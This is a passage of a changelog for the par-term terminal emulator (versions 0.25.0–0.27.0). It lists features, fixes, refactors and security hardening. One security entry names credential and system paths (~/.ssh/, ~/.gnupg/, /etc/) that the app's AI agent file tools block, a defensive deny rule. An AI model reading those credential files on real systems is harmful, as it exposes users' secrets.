  - **Normal Mode** — writes a plain `tmux new-session -A -s <name>` command to the PTY; tmux runs in the terminal with no par-term integration.
  - **Arrangement capture/restore** — saving an arrangement records the active control-mode session name per window; restoring reconnects each window to its saved session automatically (failures are logged as warnings, not errors).
  - **Settings UI** — a collapsible **Tmux Auto-Connect** section in the profile editor provides a session name text field and radio buttons for Control Mode vs Normal. Discoverable via settings search (`tmux`, `tmux session`, `auto-connect`).
  - Auto-connect is skipped silently when `tmux_enabled = false` or when the window is already connected to a tmux gateway.
- **Remote tab title format** — two new config fields control how the tab title is displayed when shell integration detects a remote host (via SSH):
  - `remote_tab_title_format` — choose between `user_at_host` (e.g. `alice@server`, default), `host` (hostname only), or `host_and_cwd` (e.g. `server:~/projects`). The `host_and_cwd` format abbreviates the remote user's home directory to `~` using the remote username, not the local `$HOME`.
  - `remote_tab_title_osc_priority` — when `true` (default), an explicit OSC title sequence (`\033]0;...`) takes priority over the remote format; when `false`, the format always wins.
  - Both options are exposed in **Settings → Window → Tab Bar** with a combo box and checkbox below the existing "Tab title mode" control. All six new options are discoverable via settings search (`remote tab title`, `ssh title`, `osc priority`, etc.).
- **Workflow action types** — three new custom action types enable multi-step automation without leaving the terminal:
  - **`sequence`** — runs a list of actions in order. Each step has an optional `delay_ms` and an `on_failure` policy (`abort` / `stop` / `continue`). Sequences can nest inside other sequences; circular references are detected at execution time and show an error toast.
  - **`condition`** — evaluates a check and branches to a different action based on the result. Five check kinds: `exit_code`, `output_contains`, `env_var`, `dir_matches` (glob), `git_branch` (glob). Standalone use dispatches `on_true_id` / `on_false_id`; as a sequence step, the result drives the step's `on_failure` behavior.
  - **`repeat`** — runs a single action up to N times with an optional delay between iterations. Supports `stop_on_success` and `stop_on_failure` for early exit.
- **`capture_output` for `shell_command` actions** — set `capture_output: true` to capture the command's stdout+stderr (capped at 64 KB) and exit code. Subsequent `condition` checks against `exit_code` or `output_contains` read from this captured context. The Settings UI exposes a checkbox to enable this per-action.
- **Clone button for custom actions** — each custom action row in Settings → Actions now has a "Clone" button that duplicates the action, appends `-copy` to its title, assigns a fresh ID, and inserts the copy immediately below the original. The keybinding and prefix char are cleared on the clone to avoid immediate conflicts.

### Fixed
- **Clicking between native split panes no longer triggers text highlighting** — switching pane focus set `button_pressed = true` on the old pane before `focus_pane_at()` transferred focus, leaving the old pane with a stale flag that was never cleared (mouse release only clears the currently-focused pane). When the user clicked back to the old pane, the early-return in the pane-focus path skipped `click_pixel_position` setup, but the stale `button_pressed = true` combined with the pane's previous `click_pixel_position` caused the next mouse-move to satisfy the drag-selection threshold, spuriously highlighting text. The fix clears `button_pressed` on the old pane via `pane_manager.get_pane_mut()` inside the focus-switch block.
- **Tab click no longer leaves a stuck selection highlight** — if the user dragged from the terminal into the tab bar and released the mouse there, `handle_left_mouse_release()` was never called (the tab bar early-return fired first), leaving `is_selecting = true` and a visible text-selection highlight that persisted until the next terminal click. The guard that already cleared `button_pressed` before any early returns now also clears `is_selecting`.
- **Local tab titles no longer show only the hostname** — `shell_integration_hostname()` returns the local machine's hostname for any terminal with shell integration active, not just SSH sessions. The remote-host branch was therefore always taken, applying the remote title format (hostname only) to local tabs. Fixed by comparing the reported OSC 7 hostname against `hostname::get()` and only treating the tab as remote when the two differ. If the local hostname cannot be determined the tab is conservatively treated as local.
- **Braille spinner characters render in the tab bar** — egui's default fonts and the bundled Nerd Font Symbols do not cover the Braille Patterns Unicode block (U+2800–U+28FF), causing Claude Code's thinking indicator (⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏) to render as □. A platform-specific system font that covers the full Braille block is now loaded as a fallback (Apple Braille.ttf on macOS; DejaVu Sans Mono / GNU FreeMono on Linux; Segoe UI Symbol on Windows).
- **Text selection now works in native split panes** — clicking within the already-focused pane no longer silently blocked selection anchoring. The pane-focus handler previously returned early for every click in multi-pane mode (including clicks within the already-focused pane), preventing the selection anchor from ever being stored.
- **Selection highlight row alignment in native split panes** — drag-selection rows were up to half a cell off because the renderer's vertical centering offset (`center_offset_y`) was not subtracted in `pixel_to_pane_cell`. The coordinate mapping now mirrors the same centering formula used by `gather_pane_render_data`.
- **Split-pane divider highlight no longer gets stuck** — the hover highlight on native pane dividers could freeze permanently after a drag-resize if the mouse button was released outside the terminal area (e.g. in the tab bar, profile drawer, or context menu). Root cause: those early-return paths in the mouse-button handler skipped the `button_pressed = false` update, leaving `dragging_divider` set with `button_pressed` still `true`. All subsequent mouse moves then hit the divider-dragging early-return in `handle_mouse_move`, bypassing hover detection entirely. Fixed with two changes: (1) `button_pressed` is now cleared to `false` at the top of `handle_mouse_button` on left-button release before any early returns; (2) `handle_mouse_move` detects when `dragging_divider` is set but `button_pressed` is false, clears the stuck drag state, and falls through to hover detection so the highlight clears immediately.
- **Shell integration installer uses `$HOME`** — the source and PATH lines written to `.bashrc` / `.zshrc` / `config.fish` during shell integration install now use `$HOME/` instead of the literal home-directory path, making the entries portable across user renames and shared dotfile repositories.
- **Scrollback flash in tmux when mouse tracking lock is contended** — when a mouse scroll event arrived while the terminal write lock was held by the PTY reader, par-term failed to detect that tmux had mouse tracking enabled and incorrectly handled the scroll locally, briefly scrolling par-term's own scrollback buffer (showing old tmux output) instead of forwarding the event to tmux. The fix skips the scroll event entirely on lock contention so it is re-evaluated on the next tick. Also added a per-pane cell cache so lock misses during rendering reuse the last successfully gathered cells instead of rendering an empty pane, and fixed the `extract_tab_cells` lock-failure fallback which hardcoded `is_alt_screen: false`, causing prettifier state thrashing.
- **Session storage tests compile with tmux session field** — added missing `tmux_session_name` field to test `SessionWindow` initializers.

---

## [0.27.0] - 2026-03-12

### Security
- **Trigger `i_accept_the_risk` guard** — triggers with `prompt_before_run: false` now require an explicit `i_accept_the_risk: true` field; execution is blocked with an audit warning if absent. Every no-prompt execution is logged at warn level.
- **Shader installer requires checksum** — installing shaders from a GitHub release without a `.sha256` asset now returns a hard error instead of proceeding with a warning.
- **Custom SHA-256 replaced with `sha2` crate** — removed the hand-rolled SHA-256 implementation in the shader installer; uses the `sha2` workspace dependency.
- **Prettifier external commands default-deny** — `ExternalCommandRenderer` now refuses execution when `allowed_commands` is empty (the default); users must explicitly list permitted commands.
- **Clipboard paste control-char warning** — adds `warn_paste_control_chars` config option (default `true`) that logs a warning when clipboard content contains VT escape sequences.
- **`O_NOFOLLOW` for debug log file** — the debug log open path on Unix now uses `O_NOFOLLOW` to close a TOCTOU symlink-race window.
- **`allow_all_env_vars` startup warning** — a prominent warning is emitted at startup when `allow_all_env_vars: true` is detected in config, recommending a local-only override file.
- **Session logging warning** — a one-time notice is printed when session logging starts, showing the log path and advising that sensitive data may be captured.

### Added
- **`split_pane` custom action** — a new action type that splits the active pane and optionally runs a command in the new pane. Supports two command modes:
  - **Shell mode** (`command_is_direct: false`, default): the command is sent as text to the shell with a trailing newline; the shell stays running when the command finishes.
  - **Direct mode** (`command_is_direct: true`): the new pane's PTY runs the command directly as its process; the pane closes automatically when the command exits. Best for interactive tools like `htop`, `vim`, or `watch`.
- **`new_tab` custom action** — custom actions can now open a new tab and optionally send a command to that tab's shell after launch. The settings UI exposes this as a dedicated **New Tab** action type with a multiline command editor.
- **Custom-action prefix mode** — custom actions can now be triggered with a tmux-style two-stroke binding: configure a global `custom_action_prefix_key`, assign a single-character `prefix_char` to each action, then press the prefix key, release it, and press that character. The settings UI exposes both fields, supports recording the prefix combo, warns about duplicate prefix chars and prefix-key conflicts, keeps the prefix toast visible while the mode is armed, and lets you cancel prefix mode with `Esc`.
- **`split_percent` for `split_pane` actions** — both custom actions and trigger `split_pane` now accept a `split_percent` field (10–90, default `66`). This controls how much of the current pane the *existing* pane retains after the split; the new pane receives the remainder. Keyboard-shortcut splits (`Ctrl+\` etc.) are unaffected and continue to split 50/50. The settings UI displays the percent in the type indicator (`[Split-vert-66]`) and exposes a drag-control in the editor. Config example: `split_percent: 66`.
- **`split_pane` trigger action** — triggers can now open a new horizontal or vertical pane and optionally run a command in it when a regex pattern matches terminal output. Supports `send_text` and `initial_command` sub-types for the post-split command, and a `target` field (`active` or `source`) for future per-pane source tracking.
- **`prompt_before_run` confirmation dialog** — dangerous trigger actions (`RunCommand`, `SendText`, `SplitPane`) now show an interactive modal dialog before executing. The dialog offers three choices: **Allow Once** (run this one time), **Always Allow** (auto-approve for the rest of the session), and **Deny** (discard). Setting `prompt_before_run: false` bypasses the dialog; the rate-limiter and command denylist still apply.
- **`typecheck` Makefile target** — `make typecheck` runs `cargo check --workspace`; also added to `make checkall`.
- **Sub-crate READMEs** — created README.md for 11 previously undocumented sub-crates: `par-term-acp`, `par-term-fonts`, `par-term-input`, `par-term-keybindings`, `par-term-prettifier`, `par-term-render`, `par-term-scripting`, `par-term-settings-ui`, `par-term-terminal`, `par-term-tmux`, `par-term-update`.
- **`ATLAS_SIZE` constant** — replaced 16 scattered `2048.0` magic literals in the render pipeline with `pub(crate) const ATLAS_SIZE: f32 = 2048.0;`.
- **151 docstrings** added to `par-term-config/src/defaults/` functions and other undocumented public API items.
- **`//!` crate-level doc comment** added to `par-term-input/src/lib.rs`.
- Updated `par-term-emu-core-rust` dependency to v0.41.0 (adds `TriggerAction::SplitPane` / `ActionResult::SplitPane`).

### Changed
- **`require_user_action` renamed to `prompt_before_run`** on trigger definitions. The old name is accepted as a YAML alias — existing config files continue to work without modification.
- **Settings window opens 10% wider** by default, giving the custom-actions editor and list more room before truncation.
- **Rust toolchain pinned to 1.91.0** — `release.yml` `RUST_VERSION` updated from `1.85.0` to `1.91.0` to match CI; `rust-toolchain.toml` channel pinned from `"stable"` to `"1.91.0"`.
- **`rust-version = "1.91"` added to all 14 sub-crate `Cargo.toml` files** — aligns MSRV declarations across the workspace.
- **Removed redundant `resolver = "2"`** from root `Cargo.toml` (Edition 2024 defaults to resolver v2).
- **`Tab::Drop` no longer sleeps 50 ms** — removed the blocking `std::thread::sleep(50ms)` on tab close; `abort()` is non-blocking.
- **Render-path `.unwrap()` replaced with `.expect()`** — the 3 `unwrap()` calls in `par-term-render/src/renderer/rendering.rs` now carry descriptive invariant messages.
- **Keyboard shortcuts doc corrected** — Linux/Windows column for Next/Prev tab and Move tab left/right now shows `Ctrl+Shift` (was `Cmd+Shift`).
- **README updated to v0.27.0 and Rust 1.91+**.

### Fixed
- "Skip This Version" in the update dialog now persists across restarts — the `save_config` flag from the render pass was not being acted on, so `skipped_version` was never written to disk.
- URL and file path detection now strips trailing sentence punctuation (`.`, `!`, `?`) so that paths at the end of sentences (e.g., "the file is at ~/thefile.txt.") no longer include the trailing period in the highlight or click-to-open target.
- Custom-action prefix follow-up keys are now fully captured while prefix mode is armed, so bound prefix chars and `Esc` no longer leak through to the terminal.
- The custom-actions list now renders in its own full-width container below the prefix-key row, keeping item text left-aligned and preserving the `Edit` / `Delete` buttons on narrower settings windows.
- Custom action keybinding conflict checker no longer reports a false conflict when re-editing an action that already has a saved keybinding.
- Keybinding conflict warning in the action editor is now shown below the input row instead of inline, preventing the Record button from being pushed off-screen.
- `PageUp`/`PageDown` are now forwarded to terminal applications (e.g., `joe`, `less`, `vim`) as `\x1b[5~`/`\x1b[6~`; scrollback navigation now requires `Shift+PageUp`/`Shift+PageDown`, consistent with `Shift+Home`/`Shift+End`.
- Middle-click paste in tmux now focuses the clicked pane before pasting — a synthetic left-click press/release is sent at the cursor position when mouse tracking is active, matching iTerm2 behaviour.
- File drops now target the pane under the cursor — in split-pane and tmux modes the dropped file path is sent to the pane at the drop position instead of always going to the focused pane. In tmux gateway mode the text is routed through `send-keys` to the correct tmux pane.
- Clippy `field_reassign_with_default` violation in `par-term-config` prettifier test — replaced with struct initializer form.
- Removed dead `segment_texts()` helper from `par-term-prettifier` markdown inline tests.
- Removed 3 dead `keywords()` functions from settings-ui badge, progress-bar, and arrangements tabs.

### Performance
- **`dev-release` profile optimized** — `opt-level 2`, no LTO, `codegen-units = 16`, `incremental = true`, `strip = false` for ~1-2s incremental rebuilds at ~90-95% of full release performance.

---

## [0.26.0] - 2026-03-11

### Security
- Block `file://` URLs in dynamic profile fetcher to prevent local-file-read via SSRF.
- ACP `auto_approve` mode now always enforces `is_safe_write_path` for write-class tools.
- Shader downloads verify SHA256 checksum when a `.sha256` asset is present in the release.
- Added 50 MB response body size limit to shader downloads.
- macOS private API calls (`CGSSetWindowBackgroundBlurRadius`, SkyLight SLS) now gated behind an OS version check (≥ 13).
- ACP file/directory tools (`read_file_with_range`, `list_directory_entries`, `find_files_recursive`) block sensitive paths (`~/.ssh/`, `~/.gnupg/`, `/etc/`).
- ACP agent validates `$SHELL` is an absolute path to a known shell binary before use.
- Session data files written with `0o600` permissions; session log directories set to `0o700`.
- Config file persistence enforces `0o600` permissions to protect secrets in `env_vars`.

### Added
- `[workspace.dependencies]` table in root `Cargo.toml` centralizing 38 shared dependency versions across all 15 crates.
- `deny.toml` for `cargo-deny` license/vulnerability/ban auditing with CI integration.
- `assets/Info.plist.template` replacing inline echo chains in Makefile bundle target.
- `rust-version = "1.91"` MSRV declared in workspace `Cargo.toml`.
- `get_or_rasterize_glyph()` shared helper in `atlas.rs`, deduplicating glyph cache logic from 3 call sites.
- `SearchHighlightParams` struct replacing a 9-parameter function signature.
- `fill_visible_separator_marks()` scratch-buffer API for separator mark computation.
- Scratch buffers on `Renderer`, `CellRenderer`, and `WindowState` for per-frame allocations (divider instances, row cells, prettifier block IDs).
- Named types replacing `#[allow(clippy::type_complexity)]` in 5 locations: `ScriptPassResult`, `PrettifierRef`, `PrettifierGraphicRef`, `TerminalContext`.
- Sub-crate README files for `par-term-config`, `par-term-ssh`, `par-term-mcp`.
- `cargo install par-term` installation instructions added to README and GETTING_STARTED.
- Table of Contents added to README.md and QUICK_START_FONTS.md.

### Changed
- Split pane divider drag hit width default reduced from 8 px to 5 px.
- Reduced dark-theme tab color preset brightness by 25% for better visual comfort.
- Updated `par-term-emu-core-rust` dependency to v0.40.0.
- CI toolchain pinned to SHA-verified `dtolnay/rust-toolchain` action at `toolchain: 1.91.0`.
- CI `cargo test` now uses `--workspace` to exercise all sub-crate tests.
- `make checkall` now runs `fmt-check` instead of `fmt` to avoid mutating source during checks.
- Dev tool binaries (`test_cr.rs`, `test_grid.rs`) moved from workspace root to `src/bin/`.
- Removed `wgpu-types` feature from `par-term-prettifier`'s dependency on `par-term-config`.
- Removed 6 unused GPU utility functions from `gpu_utils.rs`; retained only `create_sampler_with_filter`.
- Removed dead `_shaping_options` variable from `pane_render/mod.rs` and `instance_buffers.rs`.
- Replaced `unreachable!()` panic with `log::warn!` fallback in `bg_instance_builder.rs`.
- GPU device poll errors now emit `log::warn!` instead of being silently discarded.

### Fixed
- tmux mouse highlight no longer gets stuck spanning all panes — when mouse tracking (e.g. tmux) consumes a press, the local selection state is now cleared so stale highlights cannot persist indefinitely.
- tmux drag-selection no longer snaps to word boundaries mid-drag — the spurious second mouse-press from the image-guard code is now suppressed when mouse tracking is already active.
- Clicking between tmux panes no longer wipes the clipboard — trackpad micro-movements are now suppressed within the same 8 px dead zone used for local text selection.
- Middle-click paste now takes priority over mouse tracking and alt-screen mode, matching iTerm2 behaviour.
- Eliminated the dark gap between powerline separator glyphs and adjacent colored segments in the tmux status bar when using background-image mode.
- Fixed regression where custom shader background was hidden by opaque default-bg cell quads; new `fill_default_bg_cells` flag controls default-bg rendering independently of `skip_solid_background`.
- `compute_visible_separator_marks` doc comment corrected to match actual implementation.
- Stale file paths in CLAUDE.md and CONTRIBUTING.md corrected to current crate locations.
- `CONFIG_REFERENCE.md` defaults updated: `window_padding` 4.0→1.0, `minimum_contrast` 1.0→0.0.
- README install instructions updated from `cargo build --release` to `make build` / `make run`.
- Expanded `docs/README.md` index and CLAUDE.md Docs Reference table to cover all current docs.

---

## [0.25.0] - 2026-03-07

### Security
- Added amber warning banner in Settings → Automation when any trigger has `require_user_action: false` (SEC-002).
- File and URL opening uses direct `process::Command` spawn (no login shell) when the editor template contains only `{file}/{line}/{col}` placeholders, eliminating shell-escape injection (SEC-003).
- ACP permission validation serializes the canonicalize-and-compare phase with a process-wide mutex, closing a TOCTOU race between concurrent checks (SEC-004).
- ACP agent subprocess spawns without a shell interpreter when the resolved command contains no shell metacharacters (SEC-005).
- Session log redaction expanded with 45 additional patterns covering API keys, AWS credentials, PEM headers, cloud/vault tokens, database passwords, and 2FA/TOTP prompts (SEC-006).
- Migrated from `serde_yml` to `serde_yaml_ng` to resolve upstream vulnerabilities.
- Enforced command allowlists for `ExternalCommandRenderer`.
- Blocked HTTP profile URLs by default; added MitM risk warnings.
- Strengthened update checker with domain allowlists and binary content validation.
- Improved permissions for session logs and MCP IPC files; added password redaction warnings for session logging.
- Prevented accidental commit of local API tokens via `.gitignore`.
- Added path traversal prevention for config paths and shader names.
- Hardened tmux command escaping to prevent truncation via null bytes.

### Added
- New `jellyfish.glsl` background shader: animated procedural jellyfish with caustic light shimmer, bioluminescent particles, and neon blue/purple palette.
- Configurable chat font size for the Assistant panel (10–24 pt slider, default 14 pt, live-reloads).
- Replace button on saved arrangement rows — captures current layout and overwrites in-place with inline confirmation.
- MP3 audio file support for alert sounds (`rodio` mp3 feature enabled); settings hint text updated to reflect WAV/MP3/OGG/FLAC.
- File picker ("Browse…") button next to each alert sound path field, with audio file type filter.
- `snap_window_to_grid` config option (default: `true`) — snaps window to exact terminal cell boundaries on resize, disabled automatically in split-pane mode.
- `link_highlight_color_enabled` config option (default: `true`) — when disabled, URLs/file paths are underlined without changing text colour.
- Configurable visual bell flash color (`notification_visual_bell_color`, default: white) with color picker in Settings → Notifications → Bell.
- `ScriptCommand` handlers for `WriteText`, `Notify`, `SetBadge`, `SetVariable`, `RunCommand`, and `ChangeConfig` with permission opt-ins and rate limiting.
- Per-pane selection state isolation: each pane owns its own selection, click tracking, and drag state.
- `UIElement` trait with GAT-based context parameter (`type Ctx<'a>`) on `TabBarUI` and `StatusBarUI`, enabling unit testing without a live GPU context.
- `RenderLoopState` sub-struct extracted from `WindowState`.
- `make install-shell-integration` Makefile target to copy shell integration scripts (bash, zsh, fish) to `~/.config/par-term/`.
- Expanded Nerd Font icon presets: "UI Actions" (16 icons) and "Navigation" (16 icons) categories, plus 4 more icons in "Status & Alerts".
- `docs/ENTERPRISE_DEPLOYMENT.md` guide covering bulk installation, MDM/Jamf packaging, and multi-user deployment.
- `docs/ENVIRONMENT_VARIABLES.md` and `docs/API.md` references.
- Three-mutex policy documented in `src/lib.rs` and `docs/MUTEX_PATTERNS.md`; try-lock failure telemetry added.
- `src/ui_constants.rs` centralizing UI layout dimensions.
- Customizable `timeout_secs` for snippet shell commands.
- 73 keybinding integration tests and 97 copy mode state machine tests.

### Changed
- Consolidated rendering: removed dormant single-pane orchestrator (`render_orchestrator.rs`, `CellRenderer::render()`, `render_sixel_graphics()`); extracted duplicated 3-phase draw sequence into `emit_three_phase_draw_calls()`; net ~450 lines removed.
- Assistant panel: suppressed "Suggested command" box when Terminal Access is enabled (command already auto-executes from the agent's code block).
- Assistant panel system guidance now clearly distinguishes fenced code-block execution (user's PTY) from the Bash tool (subprocess), with a prominent `RUNNING COMMANDS:` header.
- Pane padding: no padding in single-pane mode; split mode adds automatic base padding equal to half the divider width. Default `pane_padding` changed from `4.0` → `1.0` px; default `window_padding` changed from `0.0` → `1.0` px.
- Removed unused cursor shader parameter controls (Trail duration, Glow radius, Glow intensity) from Settings UI.
- `pause_refresh_on_blur` now defaults to `true` (reduced-FPS mode enabled when window loses focus).
- `tab_inactive_outline_only` now defaults to `true` (inactive tabs render outline-only by default).
- Dark Background, Light Background, Pastel, and High Contrast themes: all colors corrected to match iTerm2's sRGB values (converted from NSCalibratedRGBColorSpace).
- Default pane background opacity changed from 0.85 → 1.0; default font size increased from 12 → 13.
- `minimum_contrast` slider capped at 0.99; saved value of 1.0 auto-migrated to 0.0 (disabled) on load.
- Minimum contrast refactored from WCAG ratio scale (1.0–21.0) to iTerm2-compatible perceived brightness scale (0.0–1.0).
- Scrollbar settings (width, colors, autohide, command markers) moved from Terminal tab to Window tab in Settings.
- `WindowState` and `Config` decomposition continued: `RenderLoopState`, `WindowConfig`, `FontConfig`, `ScrollbackConfig`, `ThemeConfig`, `NotificationConfig` sub-structs extracted; 12 named sub-structs now in place.
- `pane_render.rs` split into `pane_render/` submodule with `cursor_overlays.rs` and `separators.rs`.
- `TerminalManager` reorganized into `progress.rs`, `terminal_config.rs`, `tmux_control.rs`, `triggers.rs`, `observers.rs`.
- `shader_metadata.rs` split into `shader_metadata/parsing.rs` and `shader_metadata/cache.rs`.
- `renderer/shaders.rs` split into `shaders/background.rs`, `shaders/cursor.rs`, `shaders/shared.rs`.
- Mutex policy documentation consolidated to `src/lib.rs`; re-export patterns standardized to consistent `pub mod` style.
- Integration tests now document the PTY device requirement and how to run with `--include-ignored`.
- Centralized config saves with a 100ms debounce; prettifier disabled by default; automatic CI triggers enabled for main and PRs.

### Fixed

#### Prettifier & Shaders
- Prettifier cell substitution now applies to pane cells (always-active path) instead of invisible `FrameRenderData.cells`; pipeline `terminal_width` tracks actual terminal dimensions; feed stride uses real cell array stride.
- Updated shader manifest: bumped to 0.24.0, added `rain-glass.glsl`, refreshed 7 stale SHA256 hashes.
- Fixed `generate_manifest.py` to exclude hidden directories and write a trailing newline.
- Custom background shaders with `custom_shader_full_content: true` now work correctly — pane content is rendered to the shader's intermediate texture before the shader runs, so CRT/bloom/dither/retro-terminal shaders can properly distort terminal content.
- Cursor shaders now render correctly in the pane path (`render_split_panes`); all content targets the cursor shader's intermediate texture when active.
- Custom background shaders (e.g., rain) no longer render as fully transparent in split-pane mode; shader render pass now uses final-mode opacity.
- Fixed translucent right-half background on macOS: all background modes now render a full-screen opaque quad via `bg_image_pipeline`; also fixed pane-viewport fill quad using pixel coordinates instead of NDC.

#### Assistant Panel / ACP
- Terminal Access auto-drive now sends an auto-context notification after each auto-executed command so the agent can see the exit code and continue multi-step tasks.
- Agent now receives a `[Terminal access enabled]` context block on each prompt when Terminal Access is enabled, fixing cases where the agent incorrectly reported having no terminal access.
- Added tooltip to the Terminal Access checkbox.
- Fixed "too many open files" error when spawning agents with large shader directories — switched from kqueue (O_EVTONLY fd per file) to FSEvents (path-based, no per-file fds).
- MCP `config_update` tool now writes IPC files to the correct directory (`~/.config/par-term/` instead of `~/Library/Application Support/par-term/`).

#### Split Pane
- Scrollbar no longer leaks from original pane to a newly-split pane.
- URL/file-path highlights and underlines no longer appear in the wrong pane; `detect_urls()` now reads from the focused pane's terminal; mouse hover and Cmd/Ctrl+Click use pane-local coordinates.
- Spurious visual bell flash after splitting panes fixed — bell count now read from the correct pane's terminal.
- Scrollbar width no longer scales with window size during resize; cache key now includes window dimensions.
- Terminal text no longer renders behind the scrollbar; focused pane column count reduced by scrollbar width when visible.
- Scrollbar GPU uniform cache now includes viewport bounds, preventing stale geometry after splits.
- Theme changes now apply to all split pane terminals, not just the primary pane.
- Restoring a session with split panes no longer causes exit on first keypress.
- Cell grid now centered within each pane, distributing remainder pixels evenly on all sides.
- Per-pane selection reads from the focused pane's terminal buffer.
- Fixed drag-selection clipboard copy using `blocking_write()` to eliminate `try_write()` race.
- Fixed clicking between tmux panes overwriting clipboard via accidental micro-selections.
- Double-click and triple-click selection no longer fails due to `try_write()` contention.

#### Cursor Rendering
- Block cursor text color setting now has visible effect (initial color changed to red `[255,0,0]`); also fixed `current_col` not incrementing on glyph resolution failure.
- Block cursor text color now applies in split-pane mode (`build_pane_instance_buffers`).
- Beam/underline cursor no longer hidden under text in pane renderer; 3-phase rendering (`cell bgs → text → cursor overlays`) added to `render_pane_to_view`.
- Hollow cursor now appears in pane renderer when window loses focus; hollow borders use alpha=1.0 independent of blink phase.
- Hollow cursor also fixed in the single-pane path: 3-phase rendering added to all three render methods; fixed hollow cursor border alpha and `is_block` guard.
- Cursor guide and cursor shadow now render in the pane path (`build_pane_instance_buffers`); hollow cursor border width reduced from 2 px to 1 px.
- Cursor remains hidden while scrolling into scrollback (`scroll_offset > 0`).

#### Rendering
- ▄/▀ half-block gradient banding fixed: half-block characters now rendered entirely via text pipeline (two quads per cell), eliminating cross-pipeline seams.
- Non-uniform text brightness fixed: `cell_width` now rounded to integer pixels at initialization, font-change, and cols/rows calculation, ensuring every glyph renders at scale 1.0.
- Fixed macOS silent exit on Cmd+, before clicking in the window: replaced `PredefinedMenuItem::quit` with a custom graceful-shutdown item; menu installed before GPU initialization.
- Semantic file-path highlighting no longer bleeds across tmux pane separators (regex stops at box-drawing characters U+2500–U+257F).
- Tab bar (left position) new-tab buttons now render at the top instead of the bottom.

#### URL / Link Detection
- URL/file hover cursor no longer flickers on every render frame; hover/cursor state now owned exclusively by `mouse_move`.
- URL/file-path highlighting now correctly applies foreground color and underline decoration in the pane render path.

#### Scrollbar
- Scrollbar cross-tab contamination fixed: `marks_override_scrollbar` only forces scrollbar visible when `scrollback_len > 0`; GPU cache key includes marks count.
- `clear` command now removes command markers from the scrollbar immediately via `ScreenCleared` event.
- Scrollbar thumb/track color changes in Settings now take effect immediately (cache reset on appearance change).

#### Shell Integration & History
- Shell integration now correctly detects running commands: OSC 133;C handler parses command text from params[2].
- Close-tab confirmation now correctly shows with the tab close button: replaced `try_write` with `blocking_read` in running-job checks.
- Close-tab/pane confirmation now routes through the full cleanup path (session undo, tab bar resize, alert sounds).
- Bash shell integration exit code capture fixed: uses `${__bp_last_ret_value:-$?}` to avoid `__bp_interactive_mode` clobbering `$?`.
- `ScrollbackMetadata::apply_event` now applies D-marker exit code correctly; `CommandHistory::update_exit_code_if_unknown` updates from any differing `Some` value.
- Command history and paste-special UI icons now use Nerd Font PUA codepoints instead of missing Unicode shapes.

#### Session Restore
- `auto_restore_arrangement` now takes priority over `restore_session` when both are enabled.
- Fixed alternating launch bug: single-pane tabs now save `pane_layout = None`; `restore_pane_layout()` guard added against old session files.

#### Search
- Search highlights (Cmd+F) now appear correctly: highlights applied to focused pane cells in `gpu_submit.rs` after `gather_pane_render_data`.
- Search navigation (▲/▼) and close (×) buttons now render correctly using Font Awesome icon codepoints.

#### Other
- Command complete alert sound now plays when a command finishes (`play_alert_sound(AlertEvent::CommandComplete)` was never called).
- PTY child processes no longer inherit `TMUX`, `TMUX_PANE`, `STY`, or `WINDOW` from the parent terminal.
- Custom shaders section in Settings → Integrations now works correctly (shader callbacks wired from main crate to settings UI).
- Badge overlay now accounts for tab bar, status bar, scrollbar, and AI inspector panel when positioning.
- Status bar separator character in Settings UI now renders correctly (TextEdit switched to monospace font).
- Wired `process_sync_actions` in TmuxSync for session, layout, output, and flow-control notifications.
- Fixed highlight flickering in `detect_urls` by preserving stale lists on lock misses.
- Resolved `window_opacity` state corruption during `render_to_texture`.
- Improved left/right modifier remapping logic.
- Resolved various panic-prone `.expect()` calls; added response size limits for update checker and ACP file reads.
- Fixed orphaned trigger processes; improved tmux control mode cleanup on session end.
- Fixed panics in command truncation with multi-byte UTF-8 characters.
- Annotated all `unsafe` blocks with `// SAFETY:` justifications.

### Refactored
- Full codebase audit (28 findings): eliminated all 23 `#[allow(clippy::too_many_arguments)]` suppressions via parameter builder structs; extracted `GlobalShaderConfig`, `AiInspectorConfig`, `StatusBarConfig` sub-structs; split 12 files exceeding 800 lines; removed all dead-code suppressions; consolidated duplicate `shell_detection` and `profile_modal_ui` implementations. 1,065 tests pass.
- Extracted `src/prettifier/` (93 files, 22,778 lines) and `src/ansi_colors.rs` into `par-term-prettifier` workspace sub-crate (R-03).
- Promoted `src/app/window_state/render_pipeline/` to `src/app/render_pipeline/` using `#[path]`; zero caller changes (R-14).
- Eliminated all 19 flat `.rs` files from `src/app/` root; moved to `window_state/`, `pane/`, `copy_mode/`, `tmux_handler/` (R-02).
- Decomposed 890-line `submit_gpu_frame()` into `update_gpu_renderer_state()`, `render_egui_frame()`, `scroll_offset_from_tab()` (R-31).
- Added 7 semantic color accessors to `ThemeColors`; migrated 250+ raw `palette[N]` indices across json/yaml/toml/xml parsers (R-34).
- Split large files: `markdown/tests.rs` → 5 sub-files (R-36); `cli.rs` → `cli/mod.rs` + `cli/install.rs` (R-37); `settings_actions.rs` 795 → 233 lines via `config_propagation.rs` (R-39); `file_transfers.rs` 780 lines → 3 modules (R-42); `copy_mode/mod.rs` 637 lines → 5 focused modules (R-46); `TabBarUI` extracted to `tab_bar_ui/state.rs` + `horizontal.rs`, `mod.rs` 714 → 361 lines (R-47).
- Extracted test files out-of-line for `xml.rs` (R-40), `regex_detector.rs` (R-41), `config_bridge.rs` → `rule_loader.rs` (R-43), `tab/mod.rs` → `pane_accessors.rs` (R-45).
- Extracted `ConfigurableDetector` subtrait; `RendererRegistry` dispatches through `as_configurable_mut()` (R-51).
- Centralized `make_block`/`make_block_with_command` test factories; removed 24 duplicate local definitions (R-30).
- Added `with_active_tab()`, `with_window()`, `request_redraw()` helpers on `WindowState` (60+ call sites); `try_with_terminal()` / `try_with_terminal_mut()` helpers on `Tab` (7 call sites).
- Created `src/platform/` consolidating platform-specific notification delivery and modifier key detection, reducing `#[cfg]` blocks across 8 files.
- Created `TerminalAccess`, `UIElement`, and `EventHandler` traits in `src/traits.rs`.
- Added per-pane state accessors on `Tab` routing through `PaneManager`; updated ~30 call sites.
- Migrated terminal access from `Mutex` to `RwLock` for better read concurrency.
- Added 128 new tests for coordinate translation, pane bounds, and file splits.

### Performance
- Eliminated per-frame GPU buffer allocations for pane backgrounds using a uniform buffer cache.
- Implemented scratch `Vec` reuse in `CellRenderer`.
- Added regex caching for triggers; replaced per-frame `StyledLine` clones with borrows.
- Integrated native filesystem watchers for config hot-reload.

### Documentation
- Added `docs/ENTERPRISE_DEPLOYMENT.md`, `docs/ENVIRONMENT_VARIABLES.md`, `docs/API.md`, `docs/MUTEX_PATTERNS.md`.
